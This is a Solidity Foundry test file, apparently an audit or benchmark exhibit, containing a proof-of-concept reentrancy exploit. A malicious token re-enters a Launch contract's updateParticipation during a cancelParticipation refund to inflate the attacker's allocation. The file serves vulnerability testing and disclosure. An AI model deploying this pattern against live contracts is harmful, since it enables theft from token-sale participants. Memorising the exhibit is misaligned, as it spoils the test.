// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract MalToken_441_L02_r1 {
    Launch public launch;
    UpdateParticipationRequest public req;
    bytes public sig;
    bool public armed;
    string public name = "Mal";
    string public symbol = "MAL";
    uint8 public decimals = 18;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;

    function configure(Launch l, UpdateParticipationRequest memory r, bytes memory s) external {
        launch = l; req = r; sig = s; armed = true;
    }
    function transfer(address to, uint256 amt) external returns (bool) {
        balanceOf[msg.sender] -= amt; balanceOf[to] += amt;
        if (armed && msg.sender == address(launch)) {
            armed = false;
            // reentry attempt while cancelParticipation refund is in flight
            launch.updateParticipation(req, sig);
        }
        return true;
    }
    function transferFrom(address from, address to, uint256 amt) external returns (bool) {
        allowance[from][msg.sender] -= amt;
        balanceOf[from] -= amt; balanceOf[to] += amt;
        return true;
    }
    function approve(address a, uint256 v) external returns (bool) { allowance[msg.sender][a] = v; return true; }
    function mint(address to, uint256 amt) external { balanceOf[to] += amt; totalSupply += amt; }
}

contract Exploit_441_L02_r1 is ExhibitHarness {
    MalToken_441_L02_r1 public mal;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // manager must register the malicious currency

        _setupLaunchGroup();
        address attacker = address(0xBAD);
        _attacker(attacker);

        // attacker deploys malicious token and manager registers it as a currency
        vm.startPrank(attacker);
        mal = new MalToken_441_L02_r1();
        mal.mint(attacker, 1_000_000e18);
        vm.stopPrank();
        vm.startPrank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId, address(mal), CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true})
        );
        vm.stopPrank();

        // attacker participates with malicious token
        bytes32 pid1 = "part1";
        bytes32 pid2 = "part2";
        _attackerParticipate(attacker, pid1, 1000e18);

        // build update request (same userId, increase tokenAmount) to fire during refund
        uint256 pk = 0xA11CE;
        UpdateParticipationRequest memory ur = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: pid1,
            newLaunchParticipationId: pid2,
            userId: testUserId,
            userAddress: attacker,
            tokenAmount: 3000e18,
            currency: address(mal),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory usig = _signRequestWithSigner(abi.encode(ur), admin.privateKey);
        vm.prank(attacker);
        mal.configure(launch, ur, usig);

        // attacker cancels; malicious token reenters updateParticipation mid-refund
        CancelParticipationRequest memory cr = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid1,
            userId: testUserId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory csig = _signRequestWithSigner(abi.encode(cr), admin.privateKey);
        vm.startPrank(attacker);
        try launch.cancelParticipation(cr, csig) {} catch {}
        vm.stopPrank();

        // harmful outcome: attacker ends up with inflated allocation via reentrant update
        uint256 userTokens = launch.getUserTokensByLaunchGroup(testLaunchGroupId, testUserId);
        uint256 malBal = mal.balanceOf(attacker);
        assertTrue(userTokens > 1000e18 || malBal > 1_000_000e18, "no reentrancy impact");
    }

    function _attackerParticipate(address attacker, bytes32 pid, uint256 tokenAmount) private {
        ParticipationRequest memory pr = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid,
            userId: testUserId,
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(mal),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequestWithSigner(abi.encode(pr), admin.privateKey);
        vm.startPrank(attacker);
        mal.approve(address(launch), type(uint256).max);
        launch.participate(pr, sig);
        vm.stopPrank();
    }
}